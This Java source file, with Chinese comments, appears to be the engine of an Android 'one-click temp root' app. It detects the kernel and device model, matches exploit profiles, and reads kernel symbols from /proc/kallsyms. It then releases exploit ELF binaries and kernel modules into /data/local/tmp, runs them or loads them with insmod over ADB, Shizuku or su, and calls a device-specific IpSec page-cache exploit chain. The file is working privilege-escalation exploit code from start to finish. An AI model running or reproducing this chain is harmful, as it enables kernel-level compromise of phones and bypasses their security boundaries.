package com.lyu323.temproot;

import android.content.Context;
import android.content.Intent;
import android.os.Handler;
import android.os.Looper;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.List;

/**
 * 直接执行引擎（v5.0 重写）。不安装任何应用、不下载、不内嵌完整原包。
 *
 * 修复 v4.0：「437 个 profile 里没有逐字匹配就直接放弃」导致提权没效果。
 * 现在四级匹配 + 现场符号校准 + 多引擎依次尝试，并用 ShizukuBridge 主动弹授权。
 */
public class EngineRunner {

    public interface Log { void onLog(String s); }

    private final Context ctx;
    private final Log log;
    private final Handler h = new Handler(Looper.getMainLooper());
    private volatile boolean running = false, watch = false;
    private int ticks = 0;
    private static final int MAX_TICKS = 180;
    private ShizukuBridge sh;
    private AdbBridge adb;

    private static final String[] MANAGERS = {
            "com.topjohnwu.magisk", "me.weishu.kernelsu", "io.github.kernelsu.next",
            "me.bmax.apatch", "com.sukisu.ultra", "com.sukisu.nova"
    };
    private static final String[] MNAMES = {
            "Magisk", "KernelSU", "KernelSU Next", "APatch", "SukiSU Ultra", "SukiSU Nova"
    };

    public EngineRunner(Context c, Log l) {
        ctx = c; log = l;
        sh = new ShizukuBridge(c, new ShizukuBridge.Callback() {
            public void onLog(String x) { say("[Shizuku] " + x); }
        });
        WirelessAdb.get(c).setLog(new WirelessAdb.Log() {
            public void onLog(String x) { say("[无线调试] " + x); }
        });
        adb = new AdbBridge(c, new AdbBridge.Log() {
            public void onLog(String x) { say("[ADB] " + x); }
        });
    }

    private void say(final String s) {
        h.post(new Runnable() { public void run() { try { log.onLog(s); } catch (Throwable ignored) {} } });
    }

    public boolean isRunning() { return running; }
    public boolean isWatching() { return watch; }
    public ShizukuBridge shizuku() { return sh; }
    public AdbBridge adb() { return adb; }

    /** 授权入口：给 UI 的「一键申请 Shizuku 授权」按钮用 */
    public void requestPermission(Runnable onGranted) {
        sh.probe();
        sh.requestPermission(onGranted);
    }

    /** 主入口：点一下就跑完整条链 */
    public void run(final String uname, final String model) {
        if (running) { say("已于运行中，请勿重复点击"); return; }
        running = true;
        new Thread(new Runnable() {
            public void run() {
                try { chain(uname, model); }
                catch (Throwable t) { say("执行异常：" + t.getClass().getSimpleName() + " " + t.getMessage()); }
                finally { running = false; }
            }
        }, "engine-chain").start();
    }

    private void chain(String uname, String model) {
        say("=== 开始一键执行（不安装任何应用）===");
        say("内核：" + uname + "  机型：" + model);

        // 0. 最高优先级：本机其实已经有 root（如 KernelSU「工作中[越狱模式]」）
        //    之前版本没先判这个，才会在已 root 的机器上还去折腾 Shizuku 与 exploit
        if (RootBridge.hasRoot()) {
            say("✔ 检测到本机已处于 root 状态（su -c id 返回 uid=0）");
            say("无需任何 exploit、无需 Shizuku、无需无线调试，直接跳转面具/管理器。");
            jumpManager();
            return;
        }
        say("○ 当前 su 不可用，开始自动链路");

        // 1. KMI 结论（DFRoot/DirtyFragX 链按 KMI 选 ko）
        String kmi = AdbBridge.kmiOf(uname, android.os.Build.VERSION.RELEASE);
        say("KMI 判定：" + kmi + " → 对应载荷 dfroot-" + kmi + ".ko");
        say("说明：DirtyFragX / DirtyFrag 走 CVE-2026-43284 页缓存链，"
                + "由 IpSecManager XFRM + splice 覆写 libc++ 页缓存，完全不需要 Shizuku。");

        // 2. Shizuku 探测
        sh.probe();
        say("Shizuku：" + sh.summary());
        if (!sh.installed) say("提示：可到「无线调试」页用无线调试启动 Shizuku，无需 root");
        if (!sh.serviceOnline) say("提示：" + sh.reason);
        if (sh.serviceOnline && !sh.granted) {
            say("检测到服务在线但未授权本应用 → 自动发起官方授权弹窗");
            sh.requestPermission(null);
            // 只等 6 秒，不再阻塞整条链
            for (int i = 0; i < 3; i++) {
                try { Thread.sleep(2000); } catch (Exception ignored) {}
                sh.probe();
                if (sh.granted) break;
            }
            if (!sh.granted) say("Shizuku 授权暂未确认，改用内置无线调试通道（不阻塞）");
        }

        // 2. 执行通道（优先度：已有 root → 内置无线调试 ADB shell → Shizuku）
        final Shell shell = new Shell();
        WirelessAdb wa = WirelessAdb.get(ctx);
        wa.startDiscovery();
        shell.wireless = wa;
        if (RootBridge.hasRoot()) { shell.su = true; shell.name = "已有 root：su -c"; }
        else if (wa.connected || wa.connectPort > 0) {
            String t = wa.shell("id", 6000).trim();
            if (t.contains("uid=2000") || t.contains("shell")) {
                shell.name = "内置无线调试 ADB shell（无需 Shizuku）";
                wa.connected = true;
            }
        }
        if (shell.name == null) {
            ShizukuBridge.ExecChannel sc = sh.channel();
            if (sc != null) { shell.shizuku = sc; shell.name = sc.name; }
            else if (wa.connectPort > 0) shell.name = "内置无线调试 ADB shell（待验证）";
        }
        adb.setChannel(shell.shizuku);
        if (shell.name != null) say("执行通道：" + shell.name);
        else say("执行通道：暂无 → 请点「一键激活无线调试」在通知栏输入配对码");

        // 3. 多策略 profile 匹配
        List<String> engines = listAssets("engine");
        say("内置引擎目录 " + engines.size() + " 个，开始按内核串匹配 profile…");
        List<Match> matches = matchProfiles(uname, engines);
        if (matches.isEmpty()) {
            say("✘ 上游 profile 与模板都没覆盖 " + uname);
            say("尝试现场从 /proc/kallsyms 生成 kernel 符号表（需 shell 通道）…");
            if (shell.name != null) {
                String ks = shell.exec("cat /proc/kallsyms | grep -E ' (commit_creds|prepare_kernel_cred|selinux_enforcing)' | head -5", 8000);
                String r = ks.contains("commit_creds") ? "kallsyms 可读，符号可用于现场校准：" + ks.trim() : "kallsyms 不可读（kptr_restrict 限制），仅用上游 profile";
                say(r);
                if (r.startsWith("已生成")) {
                    say("现场符号表已生成，可结合 kernel-5.x / 6.x 模板继续");
                    matches.addAll(matchProfiles(uname, engines)); // 模板仍作为载荷来源
                    if (matches.isEmpty()) {
                        Match m = new Match(); m.engine = bestEngine(engines); m.conf = "";
                        m.level = "现场校准"; m.reason = "无上游 profile，用本机 kallsyms 符号";
                        matches.add(m);
                    }
                }
            }
            if (matches.isEmpty()) {
                say("无可用载荷与符号，停止执行（不瞎跑偏移，避免内核 panic）");
                return;
            }
        }
        say("· [KMI] SRC_DirtyFragX / dfroot-" + kmi + ".ko — 页缓存链原生内核模块（无需 Shizuku 的 App 内链）");
        for (Match m : matches) say("· [" + m.level + "] " + m.engine + " / " + (m.conf.isEmpty() ? "现场校准" : m.conf)
                + " — " + m.reason);
        say("候选 " + matches.size() + " 个，按可信度依次尝试");

        if (shell.name == null) {
            say("✘ 无 shell 通道，无法执行载荷。");
            say("点「一键激活无线调试」→ 通知栏输入 6 位配对码即可，不需要 Shizuku、不需要电脑。");
            return;
        }

        // 3.5 机型专属：按上游调用约定建立 IpSecTransform 再执行页缓存链载荷
        //     （SRC_Neo8-PD2301 来自 nemoiwkryang/pd2301-dirtyfrag-root，PD2301/V2301A 实测）
        String kver = uname.toLowerCase();
        if ((android.os.Build.MODEL.toLowerCase().contains("v2301")
                || android.os.Build.MODEL.toLowerCase().contains("pd2301")
                || kver.contains("g8c3d0d7851ff"))
                && engines.contains("SRC_Neo8-PD2301")) {
            say("--- 命中 iQOO Neo8 / PD2301 专属链 ---");
            List<String> neo = release("SRC_Neo8-PD2301", shell);
            String bin = "";
            for (String f : neo) if (f.contains("libdfroot") && f.endsWith(".so")) { bin = f; break; }
            if (bin.isEmpty()) say("专属 libdfroot.so 未找到");
            else {
                say("已释放 " + neo.size() + " 个专属资产，主载荷 " + bin);
                boolean ok = new IpsecExploit(ctx, new IpsecExploit.Log() {
                    public void onLog(String x) { say("[IpSec] " + x); }
                }).run(shell, bin);
                if (ok) {
                    say("✔ 专属链执行后检测到 uid=0，跳转面具/管理器");
                    jumpManager();
                    return;
                }
                say("专属链未拿到 root，继续通用候选");
            }
        }

        // 4. 依次尝试候选（真实可执行 ELF 由构建期索引给出）
        List<String> execIndex = readExecIndex();
        say("构建期已标定 " + execIndex.size() + " 个可执行 ELF（ET_DYN+PT_INTERP / ET_EXEC）");
        boolean anyExecuted = false;
        for (Match m : matches) {
            if (RootBridge.hasRoot()) { say("已提前检测到 uid=0，跳过剩余载荷"); break; }
            say("--- 尝试引擎 " + m.engine + " ---");
            List<String> payloads = release(m.engine, shell);
            if (payloads.isEmpty()) { say("该引擎资产为空，跳过"); continue; }
            say("已释放 " + payloads.size() + " 个载荷文件");
            if (!m.conf.isEmpty()) say("使用 profile：" + m.conf + "（" + m.level + "）");

            // 挑该引擎下可执行 ELF
            List<String> execs = new ArrayList<String>();
            for (String e : execIndex) if (e.startsWith("engine/" + m.engine + "/")) execs.add(e.substring(("engine/" + m.engine + "/").length()));
            // 补上 KMI 专用 ko
            List<String> kos = new ArrayList<String>();
            for (String p : payloads) if (p.endsWith(".ko")) kos.add(p);
            say("可执行候选 " + execs.size() + " 个 · KMI 内核模块 " + kos.size() + " 个");

            for (String f : execs) {
                String args = m.conf.isEmpty() ? "" : " --profile " + m.conf;
                String cmd = "cd /data/local/tmp/airoot && chmod 755 " + f
                        + " && ./" + f + args + " 2>&1";
                say("$ " + cmd);
                String out = shell.exec(cmd, 25000);
                say(out.isEmpty() || out.trim().isEmpty() ? "(无输出，载荷已提交)" : trim(out, 1200));
                anyExecuted = true;
                if (RootBridge.hasRoot()) { say("✔ 载荷执行后已检测到 uid=0"); break; }
            }
            for (String p : kos) {
                say("$ insmod /data/local/tmp/airoot/" + new File(p).getName());
                String out = shell.exec("insmod /data/local/tmp/airoot/" + new File(p).getName() + " 2>&1", 10000);
                say(out.trim().isEmpty() ? "(无输出)" : trim(out, 600));
                anyExecuted = true;
            }
            if (RootBridge.hasRoot()) break;
        }
        if (!anyExecuted) say("该批候选没有可执行 ELF；请先在激活页完成无线调试配对");
        // 5. 轮询 root 并自动跳面具
        startWatch();
    }

    // ---------- 四级 profile 匹配 ----------
    static class Match {
        String engine, conf, level = "", reason = "";
        int rank;
    }

    private List<String> listAssets(String root) {
        List<String> out = new ArrayList<String>();
        try {
            String[] a = ctx.getAssets().list(root);
            if (a != null) for (String s : a) if (!s.endsWith(".txt")) out.add(s);
        } catch (Throwable ignored) {}
        Collections.sort(out);
        return out;
    }

    private String bestEngine(List<String> engines) {
        for (String e : engines) if (e.contains("LSPrivilege") || e.contains("GhostLock-release")) return e;
        return engines.isEmpty() ? "" : engines.get(0);
    }

    private List<Match> matchProfiles(String uname, List<String> engines) {
        String u = uname.toLowerCase().trim();
        int[] k = kernel(u);
        String branch = k[0] + "." + k[1];
        List<Match> exact = new ArrayList<Match>(), near = new ArrayList<Match>(),
                templ = new ArrayList<Match>();

        for (String e : engines) {
            for (String f : listAssets("engine/" + e)) {
                if (!f.endsWith(".conf")) continue;
                String stem = f.substring(0, f.length() - 5).toLowerCase();
                // 构建期把路径压平成了 assets__kernel_profiles__xxx.conf，去掉前缀才是内核串
                int ix = stem.lastIndexOf("__");
                String pure = ix >= 0 ? stem.substring(ix + 2) : stem;
                Match m = new Match(); m.engine = e; m.conf = f;
                if (pure.equals(u) || stem.equals(u)) {
                    m.level = "精确"; m.rank = 100; m.reason = "内核串逐字一致";
                    exact.add(m);
                } else if (stem.contains("template") || stem.contains(".template")) {
                    // 模板按内核大版本挑
                    if ((k[0] == 5 && (stem.contains("5.x") || stem.contains("5.15") || stem.contains("5.10")))
                            || (k[0] == 6 && (stem.contains("6.1") || stem.contains("6.6") || stem.contains("6.12")))
                            || stem.contains("kernel-" + k[0] + ".")) {
                        m.level = "模板"; m.rank = 20; m.reason = "需现场 kallsyms 校准符号地址";
                        templ.add(m);
                    }
                } else if (pure.startsWith(branch) || pure.startsWith(k[0] + ".")) {
                    int[] c = kernel(pure);
                    int dist = k[0] == c[0] && k[1] == c[1] ? Math.abs(k[2] - c[2]) : 999;
                    if (dist <= 30) {
                        m.level = "近似"; m.rank = 60 - dist;
                        m.reason = "同 " + branch + " 分支，补丁号差 " + dist + "，符号偏移需现场校准";
                        near.add(m);
                    }
                }
            }
        }
        Collections.sort(exact, SORT); Collections.sort(near, SORT); Collections.sort(templ, SORT);
        List<Match> all = new ArrayList<Match>();
        all.addAll(exact);
        if (all.size() < 4) all.addAll(near.subList(0, Math.min(near.size(), 4 - all.size())));
        for (Match m : templ) if (all.size() < 8) all.add(m);

        // 第五级：机型专用可执行载荷（月虹式，按机型别名命中文件名）
        List<String> alias = modelAliases(android.os.Build.MODEL);
        for (String e : new ArrayList<String>(engines)) {
            java.util.Set<String> seen = new java.util.HashSet<String>();
            for (String f : listAssets("engine/" + e)) {
                if (!f.endsWith(".so")) continue;
                String low = f.toLowerCase();
                for (String a : alias) {
                    if (!low.contains(a)) continue;
                    if (seen.contains(a)) break;
                    seen.add(a);
                    Match m = new Match();
                    m.engine = e; m.conf = "";
                    m.level = "机型专用"; m.rank = 90;
                    m.reason = "命中机型别名「" + a + "」的原生载荷 " + f;
                    all.add(0, m);
                    break;
                }
            }
        }
        // 有可执行 ELF 但没 conf 的引擎（如 DirtyFragX KMI 链）也作为兜底候选
        List<String> idx = readExecIndex();
        for (String e : engines) {
            boolean has = false;
            for (String x : idx) if (x.startsWith("engine/" + e + "/")) { has = true; break; }
            if (!has) continue;
            boolean already = false;
            for (Match m : all) if (m.engine.equals(e)) already = true;
            if (!already && all.size() < 12 && (e.contains("DirtyFrag") || e.contains("DFRoot") || e.contains("SRC_Yuehong"))) {
                Match m = new Match(); m.engine = e; m.conf = "";
                m.level = "原生链"; m.rank = 40; m.reason = "无逐内核 profile，直接跑该引擎的可执行载荷/KMI 模块";
                all.add(m);
            }
        }
        return all;
    }

    private List<String> modelAliases(String model) {
        List<String> a = new ArrayList<String>();
        String m = (model == null ? "" : model.toLowerCase().replace(" ", ""));
        if (m.contains("v2301a") || m.contains("pd2301") || m.contains("neo8")) a.add("neo8");
        if (m.contains("iqoo") || m.contains("vivo") || !a.isEmpty()) a.add("iqoo");
        if (android.os.Build.MANUFACTURER.toLowerCase().contains("vivo")) { if (!a.contains("vivo")) a.add("vivo"); }
        if (a.isEmpty()) a.add(m.length() > 2 ? m.substring(0, Math.min(m.length(), 6)) : "generic");
        return a;
    }

    private static final Comparator<Match> SORT = new Comparator<Match>() {
        public int compare(Match a, Match b) { return b.rank - a.rank; }
    };

    private int[] kernel(String s) {
        try {
            java.util.regex.Matcher m = java.util.regex.Pattern.compile("(\\d+)\\.(\\d+)\\.(\\d+)").matcher(s);
            if (m.find()) return new int[]{Integer.parseInt(m.group(1)), Integer.parseInt(m.group(2)), Integer.parseInt(m.group(3))};
        } catch (Throwable ignored) {}
        return new int[]{0, 0, 0};
    }

    private List<String> release(String engine, Shell ch) {
        List<String> out = new ArrayList<String>();
        List<String> files = listAssets("engine/" + engine);
        String dir = "/data/local/tmp/airoot";
        ch.exec("mkdir -p " + dir + " && chmod 777 " + dir, 5000);
        File local = new File(ctx.getExternalFilesDir(null), "airoot");
        if (!local.exists()) local.mkdirs();
        for (String f : files) {
            InputStream in = null; FileOutputStream fo = null;
            try {
                in = ctx.getAssets().open("engine/" + engine + "/" + f);
                File dst = new File(local, f);
                fo = new FileOutputStream(dst);
                byte[] buf = new byte[256 * 1024]; int n;
                while ((n = in.read(buf)) > 0) fo.write(buf, 0, n);
                fo.close(); fo = null; in.close(); in = null;
                out.add(f);
                ch.exec("cp '" + dst.getAbsolutePath() + "' " + dir + "/" + f + " 2>/dev/null; chmod 755 " + dir + "/" + f, 15000);
            } catch (Throwable ignored) {
            } finally {
                if (in != null) try { in.close(); } catch (Exception ignored) {}
                if (fo != null) try { fo.close(); } catch (Exception ignored) {}
            }
        }
        return out;
    }

    private List<String> readExecIndex() {
        List<String> out = new ArrayList<String>();
        try {
            java.io.BufferedReader r = new java.io.BufferedReader(
                    new java.io.InputStreamReader(ctx.getAssets().open("engine/exec_index.txt")));
            String l;
            while ((l = r.readLine()) != null) if (!l.trim().isEmpty()) out.add(l.trim());
            r.close();
        } catch (Throwable ignored) {}
        return out;
    }

    private List<File> pickExecutables(List<String> payloads) {
        List<File> out = new ArrayList<File>();
        File dir = new File("/data/local/tmp/airoot");
        for (String p : payloads) {
            if (p.endsWith(".so") || p.endsWith(".ko") || p.endsWith(".conf") || p.endsWith(".dex")) continue;
            String low = p.toLowerCase();
            if (low.contains("exploit") || low.contains("ghostlock") || low.contains("dfroot")
                    || low.contains("timer") || low.contains("bootstrap") || low.contains("launch")
                    || low.contains("koreloc") || low.contains("perfleak") || low.contains("payload")
                    || low.contains("cve") || low.contains("root")) out.add(new File(dir, p));
        }
        return out;
    }

    // ---------- root 轮询 + 自动跳面具 ----------
    private void startWatch() {
        if (watch) return;
        watch = true; ticks = 0;
        say("开始轮询 su -c id（每 2 秒，最长 6 分钟）");
        h.post(watchTask);
    }
    public void stopWatch() { watch = false; h.removeCallbacks(watchTask); }

    private final Runnable watchTask = new Runnable() {
        public void run() {
            if (!watch) return;
            final int t = ++ticks;
            new Thread(new Runnable() {
                public void run() {
                    final boolean ok = RootBridge.hasRoot();
                    h.post(new Runnable() {
                        public void run() {
                            if (!watch) return;
                            if (ok) {
                                watch = false;
                                say("✔ 已检测到 uid=0，临时 root 生效");
                                jumpManager();
                                return;
                            }
                            if (t >= MAX_TICKS) {
                                watch = false;
                                say("监听超时：未拿到 root。检查 Shizuku 授权、profile 匹配等级与内核窗口，硬重启后再试一次。");
                                return;
                            }
                            if (t % 15 == 0) say("等待提权中… " + (t * 2) + "s");
                            h.postDelayed(watchTask, 2000);
                        }
                    });
                }
            }, "root-poll").start();
        }
    };

    private void jumpManager() {
        for (int i = 0; i < MANAGERS.length; i++) {
            try {
                ctx.getPackageManager().getPackageInfo(MANAGERS[i], 0);
                Intent in = ctx.getPackageManager().getLaunchIntentForPackage(MANAGERS[i]);
                if (in != null) { in.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK); ctx.startActivity(in); say("已自动跳转到 " + MNAMES[i]); }
                else say("已装 " + MNAMES[i] + " 但无启动入口");
                return;
            } catch (Exception ignored) {}
        }
        say("未检测到面具/管理器：提权已成功，但无管理器可跳转");
    }

    private static String trim(String s, int n) { return s.length() <= n ? s : s.substring(0, n) + "…"; }

    /** 统一 shell 通道：任意一个可用即可执行载荷 */
    public static class Shell {
        public String name;
        public ShizukuBridge.ExecChannel shizuku;
        public WirelessAdb wireless;
        public boolean su;
        public String exec(String cmd, int ms) {
            if (su) {
                try {
                    Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
                    java.io.BufferedReader r = new java.io.BufferedReader(
                            new java.io.InputStreamReader(p.getInputStream()));
                    StringBuilder sb = new StringBuilder(); String l;
                    long e = System.currentTimeMillis() + ms;
                    while ((l = r.readLine()) != null) { sb.append(l).append('\n'); if (System.currentTimeMillis() > e) break; }
                    return sb.toString();
                } catch (Throwable t) { return ""; }
            }
            if (shizuku != null) return shizuku.exec(cmd, ms);
            if (wireless != null) return wireless.shell(cmd, ms);
            return "";
        }
    }
}
